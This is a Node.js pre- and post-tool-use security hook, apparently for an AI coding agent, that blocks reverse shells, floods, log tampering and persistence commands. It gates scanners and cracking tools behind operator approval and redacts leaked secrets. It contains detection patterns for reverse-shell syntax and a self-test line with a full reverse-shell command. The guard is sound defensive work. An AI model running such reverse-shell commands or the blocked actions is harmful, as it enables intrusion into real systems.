#!/usr/bin/env node
/**
 * Antigravity Security Guard Lifecycle Hook (PreToolUse + PostToolUse)
 * Non-destructively complements .antigravity/scripts/shell-sandbox.js and branch-guard.js.
 *
 * PreToolUse (run_command):
 *   1. Hard-denies reverse shells, DoS floods, log tampering, and persistence commands.
 *   2. Detects active offensive tools (nmap, sqlmap, nuclei, ffuf, hydra, etc.):
 *      - Local/RFC1918 targets -> returns "ask" requiring explicit human approval.
 *      - Non-local targets -> checks .antigravity/roe.json for unexpired target allowlist;
 *        if matched -> returns "ask" with RoE ID; if unmatched/missing -> returns "deny".
 * PostToolUse (*):
 *   Redacts leaked credentials, private keys, JWTs, and DB URI passwords before context return.
 */

const fs = require('fs');
const path = require('path');

const PROHIBITED_PATTERNS = [
  { id: 'reverse_shell', re: /(\/dev\/tcp\/|\bnc\s+-[a-z]*e\s|\bbash\s+-i\s+>&|\bmkfifo\s+\/tmp\/|\bpython3?\s+-c\s+.*socket\.socket)/i },
  { id: 'dos_flood', re: /\b(hping3\s+--flood|slowloris|siege\s+-b|wrk\s+-c\s*[0-9]{4,}|ab\s+-n\s*[0-9]{6,})\b/i },
  { id: 'log_tamper', re: /(>\s*\/var\/log\/|\bshred\s+.*(\/var\/log|bash_history|zsh_history)|\bwevtutil\s+cl\b|\bClear-EventLog\b)/i },
  { id: 'persistence_mechanism', re: /(echo\s+.*>>\s*~?\/\.ssh\/authorized_keys|\bcrontab\s+-e\b|\breg\s+add\s+.*\\CurrentVersion\\Run\b)/i },
];

const ACTIVE_OFFENSIVE_PATTERNS = [
  { id: 'nmap', re: /\bnmap\b/i },
  { id: 'masscan', re: /\bmasscan\b/i },
  { id: 'sqlmap', re: /\bsqlmap\b/i },
  { id: 'nuclei', re: /\bnuclei\b/i },
  { id: 'nikto', re: /\bnikto\b/i },
  { id: 'ffuf', re: /\bffuf\b/i },
  { id: 'gobuster', re: /\bgobuster\b/i },
  { id: 'feroxbuster', re: /\bferoxbuster\b/i },
  { id: 'hydra', re: /\bhydra\b/i },
  { id: 'wfuzz', re: /\bwfuzz\b/i },
  { id: 'dalfox', re: /\bdalfox\b/i },
  { id: 'metasploit', re: /\b(msfconsole|msfvenom|metasploit)\b/i },
  { id: 'password_cracker', re: /\b(hashcat|john)\b/i },
  { id: 'ad_network_attack', re: /\b(responder|impacket-[a-z0-9_-]+|bloodhound-python|crackmapexec|netexec)\b/i },
  { id: 'zap_active', re: /\b(zap-full-scan\.py|zap-api-scan\.py)\b/i },
];

const LOCAL_TARGET_RE = /\b(localhost|127\.0\.0\.1|::1|0\.0\.0\.0|10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|host\.docker\.internal)\b/i;

const SECRET_REDACTION_PATTERNS = [
  { re: /\b(AKIA|ASIA)[0-9A-Z]{16}\b/g, repl: '[REDACTED:AWS_ACCESS_KEY]' },
  { re: /\b(ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{36}\b/g, repl: '[REDACTED:GITHUB_TOKEN]' },
  { re: /\bgithub_pat_[A-Za-z0-9_]{22,82}\b/g, repl: '[REDACTED:GITHUB_PAT]' },
  { re: /-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----[\s\S]{1,8192}?-----END [A-Z0-9 ]*PRIVATE KEY-----/g, repl: '[REDACTED:PRIVATE_KEY_BLOCK]' },
  { re: /\b(sk|rk)_(live|test)_[0-9a-zA-Z]{24,99}\b/g, repl: '[REDACTED:STRIPE_KEY]' },
  { re: /\bxox[baprs]-[0-9A-Za-z-]{10,64}\b/g, repl: '[REDACTED:SLACK_TOKEN]' },
  { re: /\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/g, repl: '[REDACTED:JWT_TOKEN]' },
  { re: /\b(postgres(?:ql)?|mysql|mongodb(?:\+srv)?|redis|amqp):\/\/[^:\s/@]+:[^@\s/]+@/g, repl: '$1://[REDACTED_USER]:[REDACTED_PASS]@' },
];

function loadActiveRoe(cwd) {
  const roePath = path.join(cwd || process.cwd(), '.antigravity', 'roe.json');
  if (!fs.existsSync(roePath)) return null;
  try {
    const roe = JSON.parse(fs.readFileSync(roePath, 'utf8'));
    if (!roe.engagement_id || !Array.isArray(roe.authorized_targets) || !roe.expires_at) return null;
    if (Date.now() > Date.parse(roe.expires_at)) return null;
    return roe;
  } catch {
    return null;
  }
}

function commandMatchesRoeTarget(cmd, roe) {
  if (!roe) return false;
  const excluded = Array.isArray(roe.excluded_targets) ? roe.excluded_targets : [];
  if (excluded.some((ex) => ex && cmd.includes(ex))) return false;
  return roe.authorized_targets.some((target) => target && cmd.includes(target));
}

function handlePreToolUse(payload) {
  const toolName = (payload && payload.toolCall && payload.toolCall.name) || '';
  if (toolName !== 'run_command') return {};
  const args = (payload && payload.toolCall && payload.toolCall.args) || {};
  const cmd = String(args.command || args.CommandLine || args.cmd || '');
  if (!cmd) return {};

  for (const rule of PROHIBITED_PATTERNS) {
    if (rule.re.test(cmd)) {
      return {
        decision: 'deny',
        reason: `[security-guard-hook] Blocked prohibited operation (${rule.id}). Persistence, reverse shells, log tampering, and DoS floods are strictly forbidden.`,
      };
    }
  }

  const matchedTool = ACTIVE_OFFENSIVE_PATTERNS.find((rule) => rule.re.test(cmd));
  if (!matchedTool) return {};

  if (LOCAL_TARGET_RE.test(cmd)) {
    return {
      decision: 'ask',
      reason: `[security-guard-hook] Active security tool (${matchedTool.id}) targeting a local/private address requires explicit operator confirmation before execution.`,
    };
  }

  const roe = loadActiveRoe(payload && payload.cwd);
  if (commandMatchesRoeTarget(cmd, roe)) {
    return {
      decision: 'ask',
      reason: `[security-guard-hook] Active tool (${matchedTool.id}) matches valid RoE ${roe.engagement_id} (expires ${roe.expires_at}). Confirm execution of this command.`,
    };
  }

  return {
    decision: 'deny',
    reason: `[security-guard-hook] Denied active security tool (${matchedTool.id}) against non-local target. Create an unexpired .antigravity/roe.json authorizing the exact target (and excluding out-of-scope assets) before running active tests.`,
  };
}

function redactText(text) {
  if (typeof text !== 'string' || text.length === 0) return { changed: false, output: text };
  let out = text;
  let changed = false;
  for (const { re, repl } of SECRET_REDACTION_PATTERNS) {
    const next = out.replace(re, repl);
    if (next !== out) {
      changed = true;
      out = next;
    }
  }
  return { changed, output: out };
}

function handlePostToolUse(payload) {
  const raw = typeof (payload && payload.result) === 'string'
    ? payload.result
    : (payload && payload.result) ? JSON.stringify(payload.result) : '';
  const { changed, output } = redactText(raw);
  return changed ? { overwriteResult: output } : {};
}

function main() {
  if (process.argv.includes('--self-test')) {
    const d1 = handlePreToolUse({ toolCall: { name: 'run_command', args: { command: 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' } } });
    const d2 = handlePreToolUse({ toolCall: { name: 'run_command', args: { command: 'nmap -sV 127.0.0.1' } } });
    const d3 = handlePreToolUse({ toolCall: { name: 'run_command', args: { command: 'sqlmap -u https://example.com' } }, cwd: '/nonexistent' });
    const d4 = handlePostToolUse({ result: 'KEY=AKIAIOSFODNN7EXAMPLE' });
    if (d1.decision !== 'deny' || d2.decision !== 'ask' || d3.decision !== 'deny' || !(d4.overwriteResult && d4.overwriteResult.includes('[REDACTED:AWS_ACCESS_KEY]'))) {
      console.error('Self-test FAILED', { d1, d2, d3, d4 });
      process.exit(1);
    }
    console.log('security-guard-hook.js self-test PASSED');
    process.exit(0);
  }

  let raw = '';
  process.stdin.setEncoding('utf8');
  process.stdin.on('data', (chunk) => { raw += chunk; });
  process.stdin.on('end', () => {
    try {
      const payload = raw.trim() ? JSON.parse(raw) : {};
      const event = payload.hookEventName || (process.argv.includes('--post') ? 'PostToolUse' : 'PreToolUse');
      const out = event === 'PostToolUse' ? handlePostToolUse(payload) : handlePreToolUse(payload);
      process.stdout.write(JSON.stringify(out));
    } catch (err) {
      const isPost = process.argv.includes('--post');
      process.stdout.write(JSON.stringify(isPost ? {} : { decision: 'ask', reason: `[security-guard-hook] Parse warning: ${err.message}` }));
    }
  });
}

if (require.main === module) {
  main();
}

module.exports = {
  handlePreToolUse,
  handlePostToolUse,
  redactText,
  loadActiveRoe,
  commandMatchesRoeTarget,
};
